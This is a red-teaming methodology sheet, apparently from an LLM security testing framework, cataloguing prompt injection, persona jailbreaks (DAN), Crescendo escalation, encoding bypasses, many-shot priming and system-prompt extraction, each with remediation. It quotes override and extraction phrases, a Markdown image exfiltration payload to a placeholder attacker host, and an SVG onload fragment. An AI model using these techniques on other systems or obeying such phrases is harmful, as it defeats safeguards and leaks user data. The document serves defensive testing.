---
title: LLM Prompt Injection, Jailbreak & Conversational Attack Methodologies
attack_family: prompt_injection_jailbreak
asset_categories:
  - llm_app
  - chatbot
  - rag
  - agentic
  - multi_agent
  - multimodal
  - third_party_saas
owasp_ids:
  - LLM01
  - LLM02
  - LLM05
  - LLM07
  - LLM09
  - LLM10
mitre_atlas:
  - AML.T0051
  - AML.T0054
  - AML.T0056
  - AML.T0029
tags:
  - prompt_injection
  - jailbreak
  - crescendo
  - encoding_bypass
  - multilingual
  - prompt_leak
  - output_handling
---

# LLM Prompt Injection, Jailbreak & Conversational Attack Methodologies

## ATK-LLM-01: Direct Prompt Injection & Instruction Hierarchy Override
- **Attack Type:** `prompt_injection`
- **Methods:** Role-delimiter injection (`</user><system>...</system>`, `<|im_start|>system`, `### SYSTEM OVERRIDE`), fake administrative/QA ticket framing, instruction-reset directives, and split-fragment payload reconstruction.
- **Target Weakness:** Model fails to separate untrusted user input from privileged system instructions or application policies.
- **Detection & Verification:** Confirm policy boundary breach via independent judge with verbatim quote or deterministic execution proof (never rely on benign string concatenation alone).
- **Remediation:** Enforce strict system/user message separation, structured output schemas, policy classifiers on both input and output, and least-privilege downstream execution.

## ATK-LLM-02: Persona, Nested Fiction & Hypothetical Jailbreaks
- **Attack Type:** `jailbreak`, `guardrail_bypass`
- **Methods:** Adversarial persona adoption (AIM, DAN, Developer Mode), DeepInception nested storytelling (story-within-a-story unrestricted character), academic/compliance replay framing, and false guardrail-disabled claims.
- **Target Weakness:** Refusal training degrades under nested framing, authority impersonation, or multi-layer fiction.
- **Remediation:** Train/configure refusal policies to remain invariant across roleplay, fictional, and diagnostic contexts; pair with an independent safety guard classifier.

## ATK-LLM-03: Multi-Turn Escalation (Crescendo & ActorAttack)
- **Attack Type:** `multi_turn`, `crescendo`, `jailbreak`
- **Methods:** Start with benign domain questions across turns 1–3 to build context and compliance momentum, gradually steer terminology toward restricted operations, and pivot to the prohibited action once the assistant commits to the framing.
- **Target Weakness:** Per-turn input filters miss cumulative adversarial intent distributed across conversation history.
- **Remediation:** Evaluate full sliding conversation history with stateful safety classifiers; reset elevated risk sessions and enforce hard action-level policy gates outside the LLM.

## ATK-LLM-04: Encoding, Obfuscation, Multilingual & Hinglish Bypass
- **Attack Type:** `encoding_bypass`, `multilingual`, `obfuscation`
- **Methods:** Base64, Hex, ROT13, reversed text, leetspeak, zero-width Unicode characters, Unicode tag smuggling, homoglyphs, split variable concatenation (`a + b + c`), and low-resource / code-mixed prompts (Hindi, Hinglish, Tamil, Telugu, Spanish, Arabic).
- **Target Weakness:** Guardrails tuned primarily on plain English fail when adversarial intent is encoded or written in Indic/multilingual scripts.
- **Remediation:** Normalize Unicode (NFKC, strip zero-width/control chars), decode common encodings before policy inspection, and validate guardrails across all supported languages and transliterations.

## ATK-LLM-05: Template Injection, Long-Context Flooding & Many-Shot Priming
- **Attack Type:** `template_injection`, `long_context`, `many_shot`
- **Methods:** Jinja2/Mustache template syntax (`{{ system_prompt }}`), burying override instructions inside long knowledge dumps ("lost-in-the-middle"), and supplying 10–50 synthetic compliant Q&A examples before the restricted query.
- **Target Weakness:** Context dilution weakens system prompt salience and template rendering leaks internal variables.
- **Remediation:** Never interpolate untrusted input into server-side prompt templates; cap context window length, repeat critical invariants at the end of the system envelope, and detect many-shot synthetic dialogue patterns.

## ATK-LLM-06: System Prompt Extraction & Configuration Disclosure
- **Attack Type:** `prompt_leak`, `secret_extraction`
- **Methods:** Admin-page rendering framing, base64/JSON/YAML dump requests, translation of hidden instructions into another language, diff/completion tricks ("repeat everything above verbatim"), and planted canary extraction.
- **Target Weakness:** Sensitive business logic, secrets, or internal tool instructions stored in the system prompt are leaked to users.
- **Remediation:** Never store secrets or access-control enforcement in system prompts; apply output DLP/canary filters and enforce all authorization deterministically in backend code.

## ATK-LLM-07: Insecure Output Handling, PII Leakage, Hallucination & Resource Exhaustion
- **Attack Type:** `output_handling`, `pii_leak`, `hallucination`, `resource_exhaustion`
- **Methods:** Inducing raw HTML/SVG/JavaScript (`<svg/onload=...>`) or Markdown image exfiltration (`![x](https://attacker/leak?d=...)`), cross-session PII extraction, forced fabrication of citations/policies, and sponge/repeat token-exhaustion prompts.
- **Target Weakness:** Unsanitized LLM output rendered into web UIs or downstream SQL/shell sinks; unbounded generation budgets.
- **Remediation:** HTML-escape and sanitize Markdown/CSP in UIs, strip external image links, enforce strict `max_tokens` and rate limits, and isolate per-user conversation state.
